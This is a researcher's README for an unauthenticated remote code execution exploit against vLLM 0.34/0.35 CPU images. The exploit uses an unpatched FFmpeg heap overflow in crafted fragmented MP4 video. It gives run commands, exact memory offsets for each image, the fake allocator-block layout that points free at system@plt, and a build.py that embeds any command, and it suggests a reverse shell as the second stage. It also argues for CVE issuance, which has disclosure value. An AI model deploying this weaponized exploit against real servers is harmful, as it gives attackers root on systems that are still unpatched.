# RCE on vLLM via ffmpeg

This vulnerability is patched in upstream ffmpeg, but dependencies have yet to update because no CVE was issued. I complained about this in a blog post: [The Dangers of Private Vulnerability Disclosures Without CVEs](https://duti.dev/blog/2026/where-my-cves/).

---

Target: `vllm/vllm-openai-cpu:v0.35.0` (vLLM 0.35.0, amd64; FFmpeg 9.0.2 via the
OpenCV 5.1.0.95 wheel; static non-PIE CPython 3.14.10).

The same attack also works on `v0.34.0` (FFmpeg 8.1.x, CPython 3.12.16) with the
older addresses — see [Image versions and offsets](#image-versions-and-offsets).

Unauthenticated. Requires a model capable of video input.

## Run

```bash
docker compose up -d
# wait until the model is served:
until curl -sf http://127.0.0.1:8000/v1/models >/dev/null; do sleep 5; done

# from any host that can reach the target's TCP 8000:
python3 send.py <target-ip> 8000 Qwen/Qwen2.5-VL-3B-Instruct drain.mp4

# on the target host: read the marker from the stopped container
docker cp vllm:/tmp/pwned_s2 -
# -> uid=0(root) gid=0(root) groups=0(root)
```

The server drops the connection and exits 139 after the command; the marker is
already written, so `docker cp` works on the stopped container.

`--max-model-len 2048`, `--enforce-eager`, `--limit-mm-per-prompt ...` and the
`VLLM_CPU_*` env values are CPU-startup conveniences (the default video-model
encoder profiling is slow/large on CPU). They do not affect the media loader, the
worker pool, or the exploit path and can be dropped on a GPU / smaller model.


## Notes

- Fixed `.bss`/`_PyRuntime`/`system@plt` addresses are for this amd64 CPU image
  (`v0.35.0`, CPython 3.14.10). Other images need their own addresses — run
  `offsets.py` against the image.
- The process aborts after the command; use a detached second stage for a real
  payload.

## Image versions and offsets

The FFmpeg fix (`ae348e4aa2`, validate `per_sample_iv_size` before storing it)
was committed on 2026-09-24, after FFmpeg 9.0.2 was released (2026-09-18). It was
backported to `release/9.0` on 2026-11-23 (released as **9.0.3**, 2026-11-28) and
to `release/8.1` on 2026-11-28 (released as **8.1.4**, 2026-11-30).

OpenCV's `opencv-python-headless 5.1.0.95` wheel was uploaded on 2026-11-17 — it
bundles FFmpeg **9.0.2**, i.e. before the backports. vLLM v0.35.0 (2026-12-08)
built its image with that wheel. So **v0.35.0 is still vulnerable**; what changed
is CPython 3.12.16 → 3.14.10, so the fixed addresses moved.

| constant | v0.34.0 (CPython 3.12.16) | v0.35.0 (CPython 3.14.10) |
|---|---|---|
| `_PyRuntime` | 0x136af68 | 0x14299b0 |
| `A0` (`_PyRuntime.mem.ctx`) | 0x136aff0 | 0x1429d48 |
| `X1` (`.data` slot holding `W1`) | 0x1256ed0 | 0x13c2980 |
| `W1` (`.bss` zero slot) | 0x13db1d0 | 0x1476ed0 |
| `MEM_MALLOC` | 0x1602516 | 0x18039c0 |
| `MEM_CALLOC` | 0x1667580 | 0x18475c4 |
| `MEM_REALLOC` | 0x1651b80 | 0x182b580 |
| `MEM_FREE` | 0x1601c80 | 0x1803756 |
| `SYSTEM_PLT` | 0x11d3eb0 | 0x133f580 |

`X1`/`W1` are the same symbols in both binaries (`rl_readline_name` → `empty`),
just at new addresses. The fake-block layout inside the 255-byte write at `A0`
is unchanged: `+0x28` `obj.ctx` (= `A0+0x50`, command), `+0x48` `obj.free`
(= `system@plt`), command at `A0+0x50`.

Validated end-to-end against `vllm/vllm-openai-cpu:v0.35.0` on Azure (public IP,
unauthenticated `POST /v1/chat/completions` → `uid=0(root)` in `/tmp/pwned_s2`).

## Generating the MP4 with an arbitrary command

```bash
python3 build.py --cmd 'id>/tmp/pwned_s2' --out drain.mp4     # reproduces the shipped file
python3 build.py --cmd 'touch /tmp/pwned' --out /tmp/p.mp4    # any command, <=174 bytes
```

`build.py` constructs the fragmented MP4: the benign class-64 drain fragment, the
`tenc(16)`/`tenc(255)`, and the 4-sample `senc` that stages the two fixed-address
landings and plants the fake allocator block at `A0 = _PyRuntime.mem.ctx`
(`obj.free = system@plt`, `obj.ctx = A0+0x50` where the command lives).

Options: `--cmd TEXT`, `--out PATH`, `--drain N` (default 2000 drain samples),
`--x1/--w1/--a0` (fixed image addresses; defaults are for the v0.35.0 amd64 image).

To derive addresses for another image, run:

```bash
python3 offsets.py vllm/vllm-openai-cpu:v0.35.0
```

The allocator block (`MEM_*`) lives at `A0` in `.PyRuntime` and is read from the
binary; `X1` is any writable `.data` qword pointing to a zero `.bss` qword
(`W1`, e.g. `rl_readline_name` → `empty`).

The command runs as root, so it must fit in the 174 bytes after `A0+0x50`; use a
short reverse shell or a detached second stage.

## Process of Discovery

- I was looking at the [ZeroDay Cloud Black Hat competition](https://www.zeroday.cloud/2026-competition).
- vLLM was one of the targets which I was interested in.
- Looking at the [README](https://github.com/wiz-sec-public/zeroday-cloud-2026/tree/main/vllm), it stated that ffmpeg vulnerabilities are excluded
- That's kinda stupid. As long as you can get RCE, who cares where the vulnerability comes from.
- So I started poking at ffmpeg 8.1.x which is the version used by vLLM.
- Crawl through the commits from that point onwards to find bugs that weren't backported.
- Hit `ae348e4aa2`

```
Fixes: heap-buffer-overflow (write)
Fixes: gSJzpqrLJWHW
Fixes: ANT-2026-B5JD9MD9-poc17.mp4
Fixes: ANT-2026-B5JD9MD9-poc255.mp4
```

- Suggests that the vulnerability was first found by Anthropic. Because no CVE was issued, not backported & vLLM not updated.
- It was later backported (FFmpeg 9.0.3 / 8.1.4, end of Nov 2026), but OpenCV's 5.1.0.95 wheel (Nov 17) was built from 9.0.2, so vLLM v0.35.0 (Dec 8) still ships the vulnerable 9.0.2 — only the CPython addresses changed (3.14.10).
- Threw a bunch of tokens to weaponize it into an actual RCE.
